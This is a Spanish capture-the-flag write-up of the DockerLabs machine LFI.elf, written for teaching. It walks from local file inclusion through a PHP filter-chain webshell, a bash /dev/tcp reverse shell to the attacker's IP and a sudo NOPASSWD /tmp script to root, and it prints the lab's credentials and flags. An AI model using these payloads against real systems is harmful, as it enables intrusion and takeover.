# LFI.elf â€” DockerLabs Â· Writeup

ResoluciÃ³n completa, paso a paso, de la mÃ¡quina **LFI.elf** de [DockerLabs](https://dockerlabs.es/).

**Ruta de ataque:** Reconocimiento â†’ **LFI** â†’ divulgaciÃ³n de cÃ³digo con `php://filter` â†’ **RCE** por *PHP Filter Chains* â†’ shell `www-data` â†’ usuario `lin` â†’ `root`.

| | | | |
|---|---|---|---|
| **Plataforma** | DockerLabs | **Dificultad** | Media |
| **Atacante (Kali)** | `172.17.0.1` | **VÃ­ctima** | `172.17.0.2` |

La mÃ¡quina es un contenedor Docker. Tras desplegarla, expone un Ãºnico servicio web que serÃ¡ nuestro punto de entrada.

> ðŸ“„ Disponible tambiÃ©n como PDF: [`LFI.elf_writeup.pdf`](LFI.elf_writeup.pdf)

---

## 1. Reconocimiento

Escaneo completo de puertos y detecciÃ³n de versiones:

```bash
nmap -p- -sV --open -T4 172.17.0.2
```

- `-p-` escanea los 65535 puertos TCP.
- `-sV` identifica servicio y versiÃ³n.
- `--open` solo puertos abiertos; `-T4` acelera.

![nmap](00-nmap.png)

Ãšnico puerto abierto: **80/tcp â€” Apache httpd 2.4.58 (Ubuntu)**. SSH cerrado â†’ todo el ataque entra por la web.

---

## 2. EnumeraciÃ³n web y descubrimiento del LFI

La aplicaciÃ³n ("CTF LFI.elf") carga sus secciones mediante el parÃ¡metro `search` de `index.php`:

```
http://172.17.0.2/index.php?search=<pagina>
```

Que un parÃ¡metro controle quÃ© fichero se incluye es un patrÃ³n tÃ­pico de **Local File Inclusion (LFI)**. Lo confirmamos leyendo `/etc/passwd`:

```bash
curl -s "http://172.17.0.2/index.php?search=/etc/passwd"
```

![LFI /etc/passwd](02-lfi-etcpasswd.png)

El servidor devuelve el contenido de `/etc/passwd` â†’ **LFI confirmado**. AdemÃ¡s revela un usuario interesante: **`lin`** (uid 1001, shell `/bin/bash`).

---

## 3. DivulgaciÃ³n de cÃ³digo fuente con `php://filter`

Para leer el cÃ³digo PHP sin que el servidor lo ejecute usamos el wrapper **`php://filter`** con `convert.base64-encode`, que devuelve el fichero en Base64:

```bash
curl -s "http://172.17.0.2/index.php?search=php://filter/convert.base64-encode/resource=index.php" \
  | grep -oE "[A-Za-z0-9+/=]{80,}" | base64 -d
```

![CÃ³digo fuente de index.php](01-lfi-source.png)

El cÃ³digo confirma el fallo â€” la entrada del usuario llega sin filtrar a `include()`:

```php
if (isset($_GET['search'])) {
    $page = $_GET['search'];
    // CÃ³digo vulnerable a LFI
    include($page);
} else {
    include("pages/home.php");
}
```

---

## 4. BÃºsqueda de credenciales

Enumerando el servidor encontramos, fuera del webroot, un directorio oculto `/var/www/.secret_www-data` y, dentro del webroot, un `secret.txt`:

- `/var/www/html/secret.txt` â€” nota dirigida a *"agent lin"*.
- `/var/www/.secret_www-data/.passwd/passwords.txt` â†’ **`lin:agentelinsecreto`**
- `/var/www/.secret_www-data/agenda.txt` â†’ una lista de ~100 palabras.

![Credenciales](03-credenciales.png)

> âš ï¸ **El seÃ±uelo:** el `agenda.txt` parece un diccionario para fuerza bruta, pero es un **cebo**: ninguna de sus palabras es la contraseÃ±a. La credencial buena es la de `passwords.txt`.

![agenda.txt seÃ±uelo](04-agenda-dict.png)

---

## 5. De LFI a RCE con *PHP Filter Chains*

Las vÃ­as clÃ¡sicas (`data://`, `php://input`) no funcionan porque `allow_url_include` estÃ¡ **desactivado**. La soluciÃ³n es la tÃ©cnica de **PHP Filter Chains**: encadenando filtros de conversiÃ³n sobre `php://filter` se construye, byte a byte, un payload PHP arbitrario que el `include()` acabarÃ¡ ejecutando.

Generamos la cadena con [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) de Synacktiv, inyectando un webshell mÃ­nimo que ejecuta el parÃ¡metro `cmd`:

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]);die(); ?>' \
  | grep '^php://filter' > chain.txt
```

Cada peticiÃ³n lleva la cadena en `search` y el comando en `cmd`:

```bash
CHAIN=$(cat chain.txt)
curl -s -G "http://172.17.0.2/index.php" \
  --data-urlencode "search=$CHAIN" \
  --data-urlencode "cmd=id; whoami; hostname"
```

![RCE www-data](03-rce-www-data.png)

EjecuciÃ³n de comandos conseguida como **`www-data`** en el contenedor `446a4126e498`.

---

## 6. Reverse shell como `www-data`

Ponemos un listener en Kali y lanzamos una *reverse shell* a travÃ©s del RCE:

```bash
# En Kali (atacante):
nc -lvnp 4444

# Comando enviado a la vÃ­ctima (parÃ¡metro cmd):
bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'
```

![Reverse shell www-data](04-reverse-shell-www-data.png)

Shell interactiva como `www-data@446a4126e498`. La estabilizamos para poder usar `su`:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## 7. Escalada de privilegios: `www-data` â†’ `lin`

Ignoramos el seÃ±uelo `agenda.txt` y usamos la credencial vÃ¡lida de `passwords.txt`:

```bash
su lin
# ContraseÃ±a: agentelinsecreto
```

![su lin + flag usuario](05b-su-lin-flag-usuario.png)

Somos **`lin`** (uid=1001).

### ðŸ Flag de usuario

```bash
cat /home/lin/user.txt
# ed87c5c288f4909dde74cd499acbce92
```

---

## 8. Escalada de privilegios: `lin` â†’ `root`

Revisamos los permisos `sudo` de `lin`:

```bash
sudo -l
```

![sudo -l](06-sudo-l.png)

```
User lin may run the following commands on 446a4126e498:
    (ALL) NOPASSWD: /tmp/script.sh
```

> ðŸ”‘ **La vulnerabilidad:** `sudo` permite ejecutar `/tmp/script.sh` como root sin contraseÃ±a, pero **`/tmp` es escribible por cualquiera** y el script no es de root. Lo creamos nosotros con lo que queramos y lo lanzamos como root.

```bash
printf '#!/bin/bash\nbash -p\n' > /tmp/script.sh
chmod +x /tmp/script.sh
sudo /tmp/script.sh
id   # uid=0(root)
```

![root flag](07-root-flag.png)

**`uid=0(root)`** â€” control total de la mÃ¡quina.

### ðŸ Flag de root

```bash
cat /root/root.txt
# 2d264e1f92a8230d442750d69fba4cc5
```

---

## Resumen de la cadena de ataque

1. **Reconocimiento:** Ãºnico servicio, Apache 2.4.58 (puerto 80).
2. **LFI** en `index.php?search=` (`include($_GET['search'])` sin sanitizar) â†’ lectura de ficheros arbitrarios.
3. **DivulgaciÃ³n de cÃ³digo** con `php://filter` â†’ credenciales (y descarte del seÃ±uelo `agenda.txt`).
4. **RCE** por *PHP Filter Chains* (con `allow_url_include` off) â†’ shell `www-data`.
5. **www-data â†’ lin** con la contraseÃ±a `agentelinsecreto`.
6. **lin â†’ root** abusando de `sudo NOPASSWD` sobre un script en `/tmp` (world-writable).

## Flags

| Flag | Valor |
|------|-------|
| **Usuario** (lin) | `ed87c5c288f4909dde74cd499acbce92` |
| **Root** | `2d264e1f92a8230d442750d69fba4cc5` |

## Mitigaciones

- **LFI:** nunca pasar entrada del usuario a `include()`/`require()`. Usar lista blanca de pÃ¡ginas y deshabilitar wrappers peligrosos.
- **Credenciales:** no almacenarlas en ficheros legibles por el servidor web ni en el webroot.
- **ReutilizaciÃ³n:** evitar que la contraseÃ±a de un usuario real aparezca en ficheros de la app.
- **sudo:** `NOPASSWD` sobre un script en una ruta escribible (`/tmp`) es crÃ­tico; el script debe ser de root, no modificable por el usuario y fuera de directorios world-writable.
